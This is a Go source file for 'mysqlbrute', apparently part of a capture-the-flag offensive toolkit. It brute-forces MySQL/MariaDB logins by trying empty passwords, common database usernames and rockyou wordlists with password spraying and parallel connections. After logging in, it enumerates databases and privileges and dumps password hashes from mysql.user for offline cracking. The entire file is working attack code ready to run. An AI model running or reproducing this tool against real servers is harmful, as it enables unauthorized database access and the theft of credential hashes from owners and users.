package main

import (
	"context"
	"flag"
	"fmt"
	"io"
	"net"
	"os"
	"os/signal"
	"strconv"
	"strings"
	"syscall"
	"time"
)

const version = "1.0"
const toolName = "mysqlbrute"
const portaPadrao = 3306

var usuariosComuns = []string{
	"root", "mysql", "admin", "administrator", "dbadmin", "db", "dba", "user",
	"test", "teste", "backup", "app", "application", "web", "www", "site",
	"wordpress", "wp", "joomla", "drupal", "laravel", "django", "grafana",
	"zabbix", "nagios", "jenkins", "dev", "prod", "readonly", "guest",
}

type opcoes struct {
	comum
	tls       bool
	semVazia  bool
	recon     bool
	maxLinhas int
}

func uso() {
	fmt.Fprintf(os.Stderr, `mysqlbrute %s — brute force de login MySQL/MariaDB (irmão do formbrute, para a porta 3306)

USO
  mysqlbrute <host[:porta]> [opções]

O que ele faz sozinho, sem flag nenhuma:
  • lê o handshake: versão e plugin de autenticação (native, caching_sha2, sha256)
  • testa SENHA VAZIA em todos os usuários antes da wordlist — é a instalação padrão
  • usuários: %d comuns de banco (root, mysql, admin, wordpress, zabbix…) — ou -l/-L
  • senhas: rockyou do SecLists (as %d primeiras, -max muda), com %d sementes e as
    derivadas do usuário (root, root123, Root@123…) na frente
  • confirma todo acerto e PARA sozinho em 1130/1129 (host sem permissão ou bloqueado)
  • depois de entrar: versão, bancos, privilégios e mysql.user — os hashes saem como
    eventos 'hash', prontos para o hashcrack

ALVO
  <host[:porta]>    IP ou nome; porta %d por padrão
  -port <n>         porta (alternativa a host:porta)
  -tls              negocia TLS antes de autenticar (exigido por 'require_secure_transport')
  -sem-vazia        não testar senha vazia
  -recon=false      não ler nada depois de autenticar

CREDENCIAIS
  -l <usuario>      um usuário         | -L <arquivo>  lista de usuários
  -p <senha>        uma senha          | -P <arquivo>  wordlist (padrão: rockyou do SecLists)
  -senha-vazia      testa só a senha vazia (útil com -l)
  -max <n>          quantas senhas usar da wordlist (padrão %d; 0 = todas)
  -spray            uma senha para todos os usuários antes de trocar de senha (padrão com >1 usuário)
  -por-usuario      esgota a wordlist de um usuário antes do próximo

REDE E SAÍDA
  -t <n>            conexões em paralelo (padrão 4)
  -rate <n/s>       teto de tentativas por segundo (0 = sem teto)
  -timeout <dur>    timeout por conexão (padrão 10s)
  -a                continua depois do primeiro acerto
  -o <arquivo>      grava as credenciais achadas (user:senha por linha)
  -v                mostra cada tentativa e a resposta literal do servidor
  -json             NDJSON em stdout (contrato em ../EVENTOS.md)

EXEMPLOS
  mysqlbrute 172.20.11.5                    # senha vazia + usuários comuns + rockyou
  mysqlbrute 172.20.11.5 -l root -max 0     # root, wordlist inteira
  mysqlbrute alvo.lab -l wordpress -p 'senha-do-wp-config'   # confere credencial vazada
  mysqlbrute 172.20.11.5 -json | tee ctf-01/logs/mysqlbrute.ndjson

Sai com 0 quando achou credencial, 1 quando não achou, 2 em erro de uso.
Brute force é ÚLTIMO recurso (ctf.md §3): se está arrastando, o vetor é outro.
`, version, len(usuariosComuns), 5000, len(senhasSemente), portaPadrao, 5000)
}

func parse(args []string) opcoes {
	var o opcoes
	fs := flag.NewFlagSet(toolName, flag.ContinueOnError)
	fs.SetOutput(io.Discard)
	fs.Usage = uso
	fs.IntVar(&o.porta, "port", portaPadrao, "")
	fs.BoolVar(&o.tls, "tls", false, "")
	fs.BoolVar(&o.semVazia, "sem-vazia", false, "")
	fs.BoolVar(&o.recon, "recon", true, "")
	fs.IntVar(&o.maxLinhas, "maxlinhas", 40, "")
	fs.StringVar(&o.usuario, "l", "", "")
	fs.StringVar(&o.listaUsuarios, "L", "", "")
	fs.StringVar(&o.senha, "p", "", "")
	fs.BoolVar(&o.senhaVazia, "senha-vazia", false, "")
	fs.StringVar(&o.listaSenhas, "P", "", "")
	fs.IntVar(&o.max, "max", 5000, "")
	fs.IntVar(&o.threads, "t", 4, "")
	fs.Float64Var(&o.rate, "rate", 0, "")
	fs.DurationVar(&o.timeout, "timeout", 10*time.Second, "")
	fs.BoolVar(&o.continuar, "a", false, "")
	fs.BoolVar(&o.spray, "spray", false, "")
	fs.BoolVar(&o.porUsuario, "por-usuario", false, "")
	fs.StringVar(&o.saida, "o", "", "")
	fs.BoolVar(&o.verbose, "v", false, "")
	fs.BoolVar(&o.jsonOut, "json", false, "")

	rest := parseComPosicional(fs, args)
	if len(rest) != 1 {
		uso()
		fmt.Fprintf(os.Stderr, "\n%s: informe exatamente um alvo\n", toolName)
		os.Exit(2)
	}
	o.alvo = rest[0]
	if h, p, err := net.SplitHostPort(o.alvo); err == nil {
		n, err := strconv.Atoi(p)
		if err != nil || n < 1 || n > 65535 {
			uso()
			fmt.Fprintf(os.Stderr, "\n%s: porta inválida em %q\n", toolName, o.alvo)
			os.Exit(2)
		}
		o.alvo, o.porta = h, n
	}
	o.validar()
	return o
}

func main() {
	o := parse(os.Args[1:])
	jsonOut = o.jsonOut
	emitBegin(os.Args[1:])

	sigCtx, cancel := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer cancel()
	ctx, stop := context.WithCancel(sigCtx)
	defer stop()

	addr := net.JoinHostPort(o.alvo, strconv.Itoa(o.porta))
	proto := &mysqlProto{addr: addr, timeout: o.timeout, usarTLS: o.tls}
	desc, err := proto.Preparar(ctx)
	if err != nil {
		fatal("%s não respondeu como MySQL: %v", addr, err)
	}
	diga("[*] alvo: mysql://%s — %s", addr, desc)
	emit("finding", ev{
		"ftype": "mysql-servico", "sev": "info",
		"title": "serviço MySQL/MariaDB exposto", "detail": desc,
		"host": o.alvo, "port": o.porta,
		"cmds": []string{fmt.Sprintf("mysql -h %s -P %d -u root -p", o.alvo, o.porta)},
	})

	m := &motor{
		o: &o.comum, p: proto, stop: stop, inicio: time.Now(),
		servico: "mysql", ftype: "mysql-credencial-fraca",
		repetir: func(t tentativa) string {
			if t.senha == "" {
				return fmt.Sprintf("mysql -h %s -P %d -u %s", o.alvo, o.porta, t.usuario)
			}
			return fmt.Sprintf("mysql -h %s -P %d -u %s -p%s", o.alvo, o.porta, t.usuario, t.senha)
		},
	}
	if o.recon {
		m.aoAcerto = func(ctx context.Context, t tentativa) { reconMySQL(ctx, proto, &o, t) }
	}
	m.abrirSaida()
	if m.saida != nil {
		defer m.saida.Close()
	}
	if o.rate > 0 {
		tk := time.NewTicker(time.Duration(float64(time.Second) / o.rate))
		defer tk.Stop()
		m.tokens = tk.C
	}

	usuarios, origem := escolherUsuarios(&o.comum, usuariosComuns)

	if !o.semVazia && o.senha == "" && !o.senhaVazia {
		if vazia(ctx, proto, &o, m, usuarios) && !o.continuar {
			os.Exit(m.encerrar())
		}
	}

	senhas, fonte := carregarSenhas(&o.comum)
	if len(usuarios) > 1 && !o.porUsuario {
		o.spray = true
	}
	if o.porUsuario {
		o.spray = false
	}
	diga("[*] usuários (%s): %s", origem, resumoLista(usuarios))
	diga("[*] senhas: %d de %s + %d sementes + derivadas do usuário", len(senhas), fonte, len(senhasSemente))
	ordem := "spray (senha × todos os usuários)"
	if !o.spray {
		ordem = "por usuário"
	}
	diga("[*] atacando em ordem de %s, %d conexões em paralelo", ordem, o.threads)

	total := len(usuarios) * (len(senhas) + len(senhasSemente) + 8)
	m.estimarRitmo(ctx, total, len(usuarios)*(len(senhasSemente)+8))
	m.rodar(ctx, usuarios, senhas, total)
	os.Exit(m.encerrar())
}

func vazia(ctx context.Context, p *mysqlProto, o *opcoes, m *motor, usuarios []string) bool {
	achou := false
	for _, u := range usuarios {
		v, det, err := p.Tentar(ctx, u, "")
		if err != nil && v == vIndefinido {
			continue
		}
		if v == vBloqueado {
			aviso("PARANDO antes da wordlist: %s", det)
			return false
		}
		if v != vAceito {
			continue
		}
		diga("[+] SEM SENHA  %s — %s", u, det)
		emit("cred", ev{
			"user": u, "secret": "", "type": "password",
			"service": "mysql", "target": net.JoinHostPort(o.alvo, strconv.Itoa(o.porta)), "valid": true,
		})
		emit("finding", ev{
			"ftype": "mysql-sem-senha", "sev": "crit",
			"title":  "MySQL aceita login sem senha",
			"detail": fmt.Sprintf("o usuário %q entra sem senha em %s:%d", u, o.alvo, o.porta),
			"host":   o.alvo, "port": o.porta, "alvo": u,
			"cmds": []string{fmt.Sprintf("mysql -h %s -P %d -u %s", o.alvo, o.porta, u)},
		})
		m.mu.Lock()
		m.achados = append(m.achados, tentativa{u, ""})
		m.mu.Unlock()
		if o.recon {
			reconMySQL(ctx, p, o, tentativa{u, ""})
		}
		achou = true
		if !o.continuar {
			return true
		}
	}
	return achou
}

func reconMySQL(ctx context.Context, p *mysqlProto, o *opcoes, t tentativa) {
	c, err := p.sessao(ctx, t.usuario, t.senha)
	if err != nil {
		return
	}
	defer c.Close()

	if l, err := c.consulta("SELECT version(), current_user(), @@hostname, @@datadir"); err == nil && len(l) > 0 {
		diga("    versão/usuário: %s", strings.Join(l[0], " | "))
		emit("loot", ev{"path": fmt.Sprintf("mysql://%s@%s:%d/", t.usuario, o.alvo, o.porta),
			"preview": strings.Join(l[0], " | ")})
	}
	if l, err := c.consulta("SHOW DATABASES"); err == nil && len(l) > 0 {
		var nomes []string
		for _, linha := range l {
			if len(linha) > 0 {
				nomes = append(nomes, linha[0])
			}
		}
		diga("    bancos (%d): %s", len(nomes), strings.Join(nomes, ", "))
		emit("loot", ev{"path": fmt.Sprintf("mysql://%s@%s:%d/", t.usuario, o.alvo, o.porta),
			"preview": "bancos: " + strings.Join(nomes, ", "), "bytes": len(nomes)})
	}
	if l, err := c.consulta("SHOW GRANTS"); err == nil && len(l) > 0 {
		for _, linha := range l {
			if len(linha) > 0 {
				diga("    %s", linha[0])
			}
		}
	}

	l, err := c.consulta("SELECT user, host, plugin, authentication_string FROM mysql.user")
	if err != nil {
		return
	}
	n := 0
	for _, linha := range l {
		if len(linha) < 4 {
			continue
		}
		usuario, host, plugin, hash := linha[0], linha[1], linha[2], linha[3]
		emit("user", ev{"user": usuario, "domain": host, "source": "mysql.user"})
		if hash == "" || hash == "NULL" {
			continue
		}
		n++
		emit("hash", ev{"value": hash, "type": plugin, "user": usuario, "source": "mysql.user"})
		if n <= o.maxLinhas {
			diga("    hash  %s@%s (%s)  %s", usuario, host, plugin, hash)
		}
	}
	if n > 0 {
		emit("finding", ev{
			"ftype": "mysql-hashes-lidos", "sev": "high",
			"title":  "hashes de senha lidos de mysql.user",
			"detail": fmt.Sprintf("%d hash(es) extraídos com a credencial %s. mysql_native_password é SHA1(SHA1(senha)) — quebrável offline.", n, t.usuario),
			"host":   o.alvo, "port": o.porta, "alvo": t.usuario,
			"cmds": []string{"hashcrack -t mysql <arquivo-com-os-hashes> -w rockyou.txt"},
		})
	}
}
